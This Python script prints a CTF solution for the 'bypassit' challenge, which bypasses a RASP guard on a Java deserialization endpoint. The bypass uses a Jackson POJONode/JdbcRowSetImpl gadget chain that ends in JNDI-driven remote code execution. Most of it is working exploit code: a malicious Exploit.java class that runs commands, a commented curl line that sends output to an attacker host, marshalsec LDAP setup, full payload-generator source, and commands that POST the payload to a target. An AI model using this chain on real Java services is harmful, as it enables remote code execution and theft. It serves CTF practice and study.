# -*- coding: utf-8 -*-
"""
bypassit CTF — Java 原生反序列化 + RASP 绕过

分析:
- /bypassIt 端点: ObjectInputStream.readObject() 进行 Java 原生反序列化
- 无参数传入，直接从 request.getInputStream() 读取序列化数据

RASP (NaiveRaspClassFileTransformer) 拦截:
  1. TemplatesImpl.getStylesheetDOM() → BLOCK (return null)
  2. AccessibleObject.setAccessible0() → BLOCK (return immediately)

绕过方案:
  Jackson POJONode + JdbcRowSetImpl + BadAttributeValueExpException

链:
  BadAttributeValueExpException.readObject()
    → val.toString() [val = POJONode(JdbcRowSetImpl)]
      → POJONode.toString() → Jackson 序列化 JdbcRowSetImpl
        → 调用所有 public getter
          → getDatabaseMetaData() → connect() → JNDI lookup → RCE

不依赖:
  - TemplatesImpl (被拦截) ✗
  - setAccessible/setAccessible0 (被拦截) ✗

Jackson 直接从 POJONode 内部调用 public getter，不需要反射设置 accessible。

需要:
  1. JNDI/LDAP 服务器 (marshalsec 或 JNDI-Injection-Exploit)
  2. 生成序列化 payload (使用下方 Java 代码)
  3. 发送 payload 到 /bypassIt 端点
"""

print("""
╔══════════════════════════════════════════════════════════╗
║     bypassit CTF — Java 反序列化 + RASP 绕过             ║
╠══════════════════════════════════════════════════════════╣
║  端点: POST /bypassIt (binary ObjectInputStream)         ║
║  RASP 拦截: TemplatesImpl + setAccessible0              ║
║  绕过: Jackson POJONode + JdbcRowSetImpl + JNDI         ║
╚══════════════════════════════════════════════════════════╝

【漏洞分析】

IndexController.bypassIt():
  ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
  ois.readObject();  // Java 原生反序列化，无过滤！

RASP (NaiveRaspClassFileTransformer) 字节码注入:
  BlockHook 对以下方法添加前置拦截:
  1. com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl
       .getStylesheetDOM() → return null
  2. java.lang.reflect.AccessibleObject
       .setAccessible0(boolean) → return (no-op)

【绕过链】

Jackson POJONode 链 (绕过 TemplatesImpl 和 setAccessible):

  BadAttributeValueExpException.readObject()
    → val.toString()
      → com.fasterxml.jackson.databind.node.POJONode.toString()
        → InternalNodeMapper.nodeToString()
          → ObjectMapper.writeValueAsString(JdbcRowSetImpl)
            → 调用 JdbcRowSetImpl 的所有 public getter
              → getDatabaseMetaData()
                → connect()
                  → InitialContext.lookup("ldap://...")
                    → RCE

该链不需要 TemplatesImpl，不需要 setAccessible。
Jackson 的 ObjectMapper 直接通过反射调用 public getter，
不需要 setAccessible (getter 是 public 方法)。

【步骤】

1. 搭建 JNDI/LDAP 服务器
   git clone https://github.com/mbechler/marshalsec.git
   cd marshalsec && mvn package -DskipTests

   # 编译恶意类
   cat > Exploit.java << 'EOF'
   public class Exploit {
       static {
           try {
               Runtime rt = Runtime.getRuntime();
               Process p = rt.exec(new String[]{"/readflag"});
               java.io.InputStream in = p.getInputStream();
               java.io.BufferedReader reader = new java.io.BufferedReader(
                   new java.io.InputStreamReader(in));
               String line;
               while ((line = reader.readLine()) != null) {
                   System.out.println(line);
               }
               // Or send via curl:
               // rt.exec(new String[]{"/bin/bash", "-c",
               //     "curl http://YOUR_IP:9999/$(/readflag|base64 -w0)"});
           } catch (Exception e) { e.printStackTrace(); }
       }
   }
   EOF
   javac Exploit.java

   # 启动 LDAP 服务器
   java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer \\
        "http://YOUR_IP:8000/#Exploit" 1389

   # 启动 HTTP 服务器 (提供 Exploit.class)
   python3 -m http.server 8000

2. 生成序列化 Payload

=== GenPayload.java ===
""")

java_code = '''
import com.fasterxml.jackson.databind.node.POJONode;
import com.sun.rowset.JdbcRowSetImpl;
import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.util.Base64;

public class GenPayload {
    public static void main(String[] args) throws Exception {
        String jndiUrl = "ldap://YOUR_IP:1389/Evil";

        // 1. 创建 JdbcRowSetImpl
        JdbcRowSetImpl jdbc = new JdbcRowSetImpl();
        jdbc.setDataSourceName(jndiUrl);

        // 2. 创建 POJONode 包装 JdbcRowSetImpl
        POJONode node = new POJONode(jdbc);

        // 3. 创建 BadAttributeValueExpException
        BadAttributeValueExpException bav =
            new BadAttributeValueExpException(null);

        // 4. 反射设置 val 字段为 POJONode
        Field valField = BadAttributeValueExpException.class
            .getDeclaredField("val");
        valField.setAccessible(true);
        valField.set(bav, node);

        // 5. 序列化
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(bav);
        oos.close();

        String payload = Base64.getEncoder().encodeToString(
            baos.toByteArray());
        System.out.println("Payload (base64): " + payload);

        // 保存到文件
        java.nio.file.Files.write(
            java.nio.file.Path.of("payload.b64"),
            payload.getBytes());
        System.out.println("Saved to payload.b64");
    }
}
'''

print(java_code)
print("""
3. 编译并运行
   # 提取依赖 JAR
   cd bypassit1
   unzip bypassit.jar BOOT-INF/lib/jackson-databind-2.13.3.jar
   unzip bypassit.jar BOOT-INF/lib/jackson-core-2.13.3.jar
   unzip bypassit.jar BOOT-INF/lib/jackson-annotations-2.13.3.jar

   javac -cp "BOOT-INF/lib/*" GenPayload.java
   java -cp "BOOT-INF/lib/*:." GenPayload

4. 发送 Payload
   PAYLOAD=$(cat payload.b64)
   curl -X POST --data-binary @<(echo $PAYLOAD | base64 -d) \\
        "http://TARGET:8080/bypassIt"

   或者用 Python:
   import requests, base64
   with open('payload.b64') as f:
       payload = base64.b64decode(f.read())
   requests.post('http://TARGET:8080/bypassIt', data=payload)
""")
